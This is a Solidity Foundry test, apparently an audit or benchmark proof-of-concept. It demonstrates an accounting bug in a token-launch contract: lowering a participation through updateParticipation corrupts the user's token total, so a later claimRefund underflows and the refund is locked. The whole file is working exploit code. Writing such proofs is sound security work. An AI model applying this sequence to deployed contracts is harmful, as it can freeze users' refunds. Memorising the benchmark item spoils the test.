// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L04_r2 is ExhibitHarness {
    bytes32 constant GROUP_A = keccak256("groupA");
    bytes32 constant GROUP_B = keccak256("groupB");
    bytes32 constant USER1_ID = keccak256("user1");
    bytes32 constant USER2_ID = keccak256("user2");
    bytes32 constant PART_A = keccak256("partA");
    bytes32 constant PART_B1 = keccak256("partB1");
    bytes32 constant PART_B2 = keccak256("partB2");

    function exploit() internal override {
        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        // Baseline: group A completes and user2's claimRefund succeeds.
        _createGroup(GROUP_A, 1);
        _participate(user2, GROUP_A, PART_A, USER2_ID, 1000e18);
        _setStatus(GROUP_A, LaunchGroupStatus.COMPLETED);
        bytes memory dataBefore = _claimRefundData(GROUP_A, PART_A, USER2_ID, user2);
        vm.prank(user2);
        bool okBefore = _probe("claimRefund", address(launch), dataBefore);
        assertTrue(okBefore, "baseline claimRefund failed");

        // Group B: user1 participates at price 2, then updates down to 750 tokens.
        _createGroup(GROUP_B, 2);
        _participate(user1, GROUP_B, PART_B1, USER1_ID, 1000e18);
        _updateParticipation(user1, GROUP_B, PART_B1, PART_B2, USER1_ID, 750e18);

        uint256 userTokens = launch.getUserTokensByLaunchGroup(GROUP_B, USER1_ID);
        ParticipationInfo memory info = launch.getParticipationInfo(PART_B2);
        assertLt(userTokens, info.tokenAmount, "userTokens not corrupted");

        // Complete group B and probe claimRefund; _processRefund underflows.
        _setStatus(GROUP_B, LaunchGroupStatus.COMPLETED);
        bytes memory dataAfter = _claimRefundData(GROUP_B, PART_B2, USER1_ID, user1);
        vm.prank(user1);
        bool okAfter = _probe("claimRefund", address(launch), dataAfter);
        assertFalse(okAfter, "refund should be locked by underflow");
    }

    function _createGroup(bytes32 groupId, uint256 price) private {
        CurrencyConfig memory cfg =
            CurrencyConfig({tokenPriceBps: price * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
    }

    function _participate(address user, bytes32 groupId, bytes32 partId, bytes32 userId, uint256 tokenAmount)
        private
    {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 cost = _getCurrencyAmount(groupId, address(currency), tokenAmount);
        vm.startPrank(user);
        currency.approve(address(launch), cost);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateParticipation(
        address user,
        bytes32 groupId,
        bytes32 prevId,
        bytes32 newId,
        bytes32 userId,
        uint256 tokenAmount
    ) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.updateParticipation(req, sig);
    }

    function _setStatus(bytes32 groupId, LaunchGroupStatus status) private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(groupId, status);
    }

    function _claimRefundData(bytes32 groupId, bytes32 partId, bytes32 userId, address user)
        private
        view
        returns (bytes memory)
    {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        return abi.encodeWithSelector(Launch.claimRefund.selector, req, sig);
    }
}
